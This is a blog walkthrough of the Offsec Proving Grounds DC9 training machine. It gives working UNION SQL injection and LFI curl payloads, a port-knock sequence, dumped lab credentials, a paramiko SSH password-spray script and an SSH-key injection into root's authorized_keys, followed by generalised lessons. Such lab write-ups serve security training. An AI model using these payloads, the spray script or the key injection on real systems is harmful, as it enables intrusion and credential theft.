---
layout: post
title: "Offsec Proving Grounds - Dc9 Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-11-29
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, sqli, lfi, port-knocking, ssh-spray]
img: ":2026-11-29-dc9/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**DC9** — Linux · Intermediate Difficulty

Attack surface: sqli, lfi, port-knocking, ssh-spray, sudo-binary.

**local.txt:** `4e676b110e0eba54d89be5d9223c8b3b`
**proof.txt:** `ada1732bc2892bb411d36acd1419ec87`

IP: 192.168.164.209
Kali: 192.168.45.218
Description: MySQL UNION SQLi (6 cols) → credential dump → LFI reads /etc/knockd.conf → port knock (7469,8475,9842) opens SSH → paramiko SSH spray → janitor home secrets → fredf sudo PyInstaller binary (arbitrary read+append as root) → SSH key inject → root

local.txt flag: 4e676b110e0eba54d89be5d9223c8b3b
proof.txt flag: ada1732bc2892bb411d36acd1419ec87

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

## Vulnerabilities

| Vulnerability | Service | Impact |
|---|---|---|
| UNION SQLi | results.php (POST search=) | Full DB dump — credentials |
| LFI | manage.php?file= | Arbitrary file read — knockd.conf, /etc/passwd |
| Weak SSH credentials | SSH (port-knocked) | Shell as multiple users |
| sudo PyInstaller binary (read+append as root) | /opt/devstuff/dist/test/test | Arbitrary file write as root → root shell |

## Attack Chain

1. Rustscan → port 80 (Apache), port 22 filtered
2. Web app: staff details with login → admin:admin
3. LFI on `manage.php?file=` → read `/etc/knockd.conf` (sequence: 7469, 8475, 9842)
4. Knock ports → SSH opens
5. UNION SQLi on `results.php` (6 columns) → dump `users.UserDetails` → 17 credentials
6. Janitor SSH → `.secrets-for-putin/passwords-found-on-post-it-notes.txt` → 6 more passwords
7. Hydra spray → `fredf:B4-Tru3-001` (Systems Administrator)
8. `sudo /opt/devstuff/dist/test/test` — reads file and appends to another as root
9. Append Kali SSH public key to `/root/.ssh/authorized_keys` → SSH as root

# Recon

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

## Enumeration

```
PORT   STATE    SERVICE
22/tcp filtered ssh      (port knocking — opens after knock 7469,8475,9842)
80/tcp open     http     Apache 2.4.38 (Debian)
```

Web app: staff details system. Login: `admin:admin`

Pages: index.php, display.php, search.php, manage.php, addrecord.php

- `manage.php?file=` — LFI confirmed (file content renders in footer)
- `results.php` POST `search=` — UNION SQLi confirmed (6 columns)

### LFI — read knockd.conf

```bash
curl -s "http://$ip/manage.php?file=../../../../../../../../../etc/knockd.conf" \
  -b "PHPSESSID=<session>"
```

Knock sequence: `7469 → 8475 → 9842`

```bash
knock $ip 7469 8475 9842
```

### UNION SQLi — dump credentials

```bash
# enumerate databases
curl -s "http://$ip/results.php" -b "PHPSESSID=<session>" \
  --data-urlencode "search=' UNION SELECT 1,schema_name,3,4,5,6 FROM information_schema.schemata-- -" | grep "Name:"

# dump users.UserDetails
curl -s "http://$ip/results.php" -b "PHPSESSID=<session>" \
  --data-urlencode "search=' UNION SELECT 1,username,3,password,5,6 FROM users.UserDetails-- -" | grep -oP "Name: \K\S+|Phone No: \K[^<]+"
```

Databases: `information_schema`, `Staff`, `users`
Table: `users.UserDetails` — columns: id, firstname, lastname, username, password, reg_date

## Users & Credentials

```
marym:3kfs86sfd
julied:468sfdfsd2
fredf:4sfd87sfd1
barneyr:RocksOff
tomc:TC&TheBoyz
jerrym:B8m#48sd
wilmaf:Pebbles
bettyr:BamBam01
chandlerb:UrAG0D!
joeyt:Passw0rd
rachelg:yN72#dsd
rossg:ILoveRachel
monicag:3248dsds7s
phoebeb:smellycats
scoots:YR3BVxxxw87
janitor:Ilovepeepee
janitor2:Hawaii-Five-0
```

## Initial Foothold

### SSH spray

`sshpass` was not installed on Kali — used `paramiko` instead (pure Python, no external binary needed):

```python
import paramiko, sys

if len(sys.argv) != 3:
    print(f"Usage: {sys.argv[0]} <target> <creds_file>")
    sys.exit(1)

TARGET = sys.argv[1]
with open(sys.argv[2]) as f:
    for line in f:
        line = line.strip()
        if not line or ':' not in line:
            continue
        user, passwd = line.split(':', 1)
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(TARGET, username=user, password=passwd, timeout=3)
            _, stdout, _ = client.exec_command("id")
            print(f"[+] {user}:{passwd} → {stdout.read().decode().strip()}")
            client.close()
        except Exception:
            print(f"[-] {user}")
```

```bash
python3 ssh_spray.py 192.168.164.209 /tmp/dc9_creds.txt
```

Additional passwords from `janitor` home (`~/.secrets-for-putin/passwords-found-on-post-it-notes.txt`):

```
BamBam01
Passw0rd
smellycats
P0Lic#10-4
B4-Tru3-001
4uGU5T-NiGHts
```

Valid SSH logins (spray results):

- `chandlerb:UrAG0D!`
- `joeyt:Passw0rd`
- `janitor:Ilovepeepee`
- `fredf:B4-Tru3-001` ← privesc path

## privsec

### sudo — /opt/devstuff/dist/test/test (read+append as root)

```bash
sudo -l
# (root) NOPASSWD: /opt/devstuff/dist/test/test
```

Source (`/opt/devstuff/test.py`):

```python
f = open(sys.argv[1], "r")
output = f.read()
f = open(sys.argv[2], "a")
f.write(output)
f.close()
```

Reads `argv[1]`, appends to `argv[2]` — both as root. Use to append SSH public key to `/root/.ssh/authorized_keys`:

```bash
# on Kali
ssh-keygen -t rsa -f /tmp/dc9_key -N ""
cat /tmp/dc9_key.pub

# on target
echo 'ssh-rsa AAAA...' > /tmp/mykey.pub
sudo /opt/devstuff/dist/test/test /tmp/mykey.pub /root/.ssh/authorized_keys

# on Kali
ssh -i /tmp/dc9_key root@192.168.164.209
```

---

## Lessons Learned

### Port knocking — why SSH shows as filtered and how to open it

**What happened:** Nmap showed port 22 as `filtered` (not closed, not open). sshd was confirmed running via `/etc/passwd` (sshd user present). The discrepancy — service running but port filtered — is the signature of port knocking.

**How port knocking works:** A daemon (knockd) watches the firewall log for connection attempts to specific ports in a defined sequence. Until the correct sequence is received, the firewall drops all traffic to SSH. Once knockd sees the sequence, it temporarily adds a rule to open SSH. The sequence and ports are defined in `/etc/knockd.conf`.

**Why read knockd.conf via LFI:** The knock sequence is a secret — it's not published anywhere on the target. The only way to get it without brute-forcing is to read the config file directly. LFI on a web app gives you arbitrary file read as `www-data`, which is enough to read `/etc/knockd.conf` (world-readable by default).

**General rule:** Any time a scan shows SSH as `filtered` (not `closed`) and the target has a web app with LFI, read `/etc/knockd.conf`. If knockd is running, that file contains the port sequence needed to open SSH. Without it, valid credentials are useless — the port never opens.

---

### UNION SQLi — NULLs don't render, use integers for column counting

**What happened:** Used `ORDER BY 1-- -` to find column count — it wasn't working due to curl shell quoting issues with single quotes. Switched to `--data-urlencode` which handles quoting. Also tried `UNION SELECT NULL,NULL...` to count columns — the response showed "0 results" for every count. No visible error indicating "wrong number of columns".

**Root cause:** NULLs are compatible with every column type so they never cause a type error, but the web app renders nothing when all selected values are NULL. The column count appeared correct but produced empty output — giving a false "working" signal.

**Fix:** Use integer literals `1,2,3...` instead of NULLs. The web app renders the integers in the output fields, so you can see which column positions appear in the HTML response. This also confirms which column positions are reflected.

```bash
# Use integers — visible in output, confirms column count AND reflection positions
' UNION SELECT 1,2,3,4,5,6-- -
```

**General rule:** Always use integers (1,2,3...) not NULLs when counting UNION columns on web apps. NULLs type-match everything but render nothing — integers type-match strings and show up in the output.

---

### curl quoting — use --data-urlencode for SQL payloads with single quotes

**What happened:** `--data "search=' ORDER BY 1-- -"` wasn't sending the single quote correctly — the shell ate it or curl encoded it wrong.

**Fix:** Use `--data-urlencode` — curl handles URL-encoding automatically, single quotes and spaces pass through correctly:

```bash
curl -s "http://$ip/results.php" -b "PHPSESSID=<session>" \
  --data-urlencode "search=' UNION SELECT 1,2,3,4,5,6-- -"
```

**General rule:** For any SQLi payload with special characters in curl, always use `--data-urlencode` not `--data`. The shell will mangle quotes and `--data` doesn't URL-encode.

---

### sshpass not installed — use paramiko for SSH spray

**What happened:** `sshpass` was not available on Kali (`command not found`). The spray script depended on it.

**Fix:** `paramiko` is a pure-Python SSH library — no external binary, works anywhere Python is installed. The spray loop is equivalent but self-contained:

```python
import paramiko
client = paramiko.SSHClient()
client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
client.connect(target, username=user, password=passwd, timeout=3)
```

**General rule:** Write SSH spray scripts with paramiko by default, not sshpass. paramiko is always available on a Kali with Python; sshpass may not be installed and requires sudo to install during an engagement.

---

### PyInstaller sudo binary — strings reveals the Python source

**What happened:** `sudo -l` showed `/opt/devstuff/dist/test/test` with NOPASSWD. The binary had no `.py` extension and no obvious source file at first glance. Running `strings` on it revealed embedded Python source code showing `open(sys.argv[1], "r")` and `open(sys.argv[2], "a")`.

**How to identify PyInstaller binaries:** `strings <binary> | grep -i "python\|\.py\|import\|def "` — PyInstaller bundles the `.py` source and bytecode inside the ELF. The source is extractable via strings or pyinstxtractor.

**Why this matters for privesc:** A PyInstaller binary compiled from Python source that runs as root with NOPASSWD is a root file read/write primitive. The source logic is visible via strings, so you can understand exactly what it does before exploiting it.

**General rule:** Always run `strings <sudo-binary>` when you find an unusual sudo binary. If it shows Python source code, it's PyInstaller-compiled — the full logic is exposed. Look for file open/write operations to understand the arbitrary read/write surface.
